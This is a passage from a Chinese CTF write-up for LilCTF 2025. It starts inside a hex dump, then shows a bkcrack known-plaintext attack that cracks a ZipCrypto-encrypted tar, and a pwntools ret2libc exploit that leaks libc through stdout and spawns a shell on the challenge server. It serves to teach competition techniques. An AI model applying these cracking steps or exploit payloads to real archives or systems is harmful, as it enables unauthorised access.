    00000010: ee ef 14 80 6c 10 06 89  16 a7 26 17 a5 96 e8 25  |....l.....&....%|
    00000020: 65 e6 89 72 32 89 86 f9  b9 86 84 38 86 39 bb 06  |e..r2......8.9..|
    00000030: 84 38 04 08 b9 c6 84 8a  07 08 b9 85 86 8b 07 3a  |.8.............:|
    00000040: bb 30 06 00 cd 11 01 ea  e0 60 90 ae e5 8d fe 91  |.0.......`......|
    00000050: ce b0 35 1e c8 3b 0c 16  61 60 c8 c8 cc 2b d1 2b  |..5..;..a`...+.+|
    00000060: a9 28 89 f5 35 e4 6a 30  e0 f9 53 25 3b 67 4d 53  |.(..5.j0..S%;gMS|
    00000070: c7 6c fe 82 8e 05 cd 8b  34 7e 4c bf

### analysis: 提前放出附件

首先看到这里是 store 压缩，显然要用魔数或里面的固定偏移值去进行明文攻击 接下来研究了下 tar 压缩包的文件结构,才发现 tar 是种归档文件，里面有好多好多填充字符

Documented artifact:
yolo@Yolo:~/Desktop/timu$ bkcrack -L 162101_misc-public-ahead.zip
bkcrack 1.7.1 - 2024-12-21
Archive: 162101_misc-public-ahead.zip
Index Encryption Compression CRC32    Uncompressed  Packed size Name
----- ---------- ----------- -------- ------------ ------------ ----------------
    0 ZipCrypto  Store       fc1c6e41         2048         2060 flag.tar

**Expected:** yolo@Yolo:~/Desktop/timu$ printf '%12s' | tr ' ' '\0' > plaintext_12nulls.bin
yolo@Yolo:~/Desktop/timu$ bkcrack -C 162101_misc-public-ahead.zip -c flag.tar -p plaintext_12nulls.bin -o 157
bkcrack 1.7.1 - 2024-12-21
[17:01:59] Z reduction using 4 bytes of known plaintext
100.0 % (4 / 4)
[17:01:59] Attack on 1286955 Z values at index 164
Keys: 945815e7 4e7a2163 e46b8f88
48.4 % (622641 / 1286955)
Found a solution. Stopping.
You may resume the attack with the option: --continue-attack 622641
[17:05:14] Keys
945815e7 4e7a2163 e46b8f88
yolo@Yolo:~/Desktop/timu$ bkcrack -C 162101_misc-public-ahead.zip -c flag.tar -k 945815e7 4e7a2163 e46b8f88 -d decrypted_flag.tar
bkcrack 1.7.1 - 2024-12-21
[17:06:37] Writing deciphered data decrypted_flag.tar
Wrote deciphered data (not compressed).
yolo@Yolo:~/Desktop/timu$ tar -xvf decrypted_flag.tar
flag.txt
yolo@Yolo:~/Desktop/timu$ ls
0                                             challenge           plaintext_12nulls.bin  web
0xGame_challenge

### analysis: 签到

真签到题,ret2libc,没有 pop rdi,用我之前找到的魔术链代替,可以泄露 IO

```text
from pwn import *
io=remote("challenge.xinshi.fun",37827)
libc=ELF('./libc.so.6')

payload=b'a'*0x70+p64(0x404040+0x900)+p64(0x4010D0)+p64(0x4011D6)
io.send(payload)
io.recvuntil(b"What's your name?\n")
base=u64(io.recv(6)+b'\x00\x00')-libc.sym._IO_2_1_stdout_
print(hex(base))
payload=b'a'*0x78+p64(base+0x000000000002a3e5+1)+p64(base+0x000000000002a3e5)+p64(base+next(libc.search("/bin/sh")))+p64(base+libc.sym.system)
io.send(payload)
io.interactive()
```

## Source

- Repository: `Lil-House/LilCTF-2025`
- Path: `players-writeup/X2cT34m/writeup.md`
- Commit: `edc97b93dfd2835a3de33409556141894865a0f8`
- URL: https://github.com/Lil-House/LilCTF-2025/blob/edc97b93dfd2835a3de33409556141894865a0f8/players-writeup/X2cT34m/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
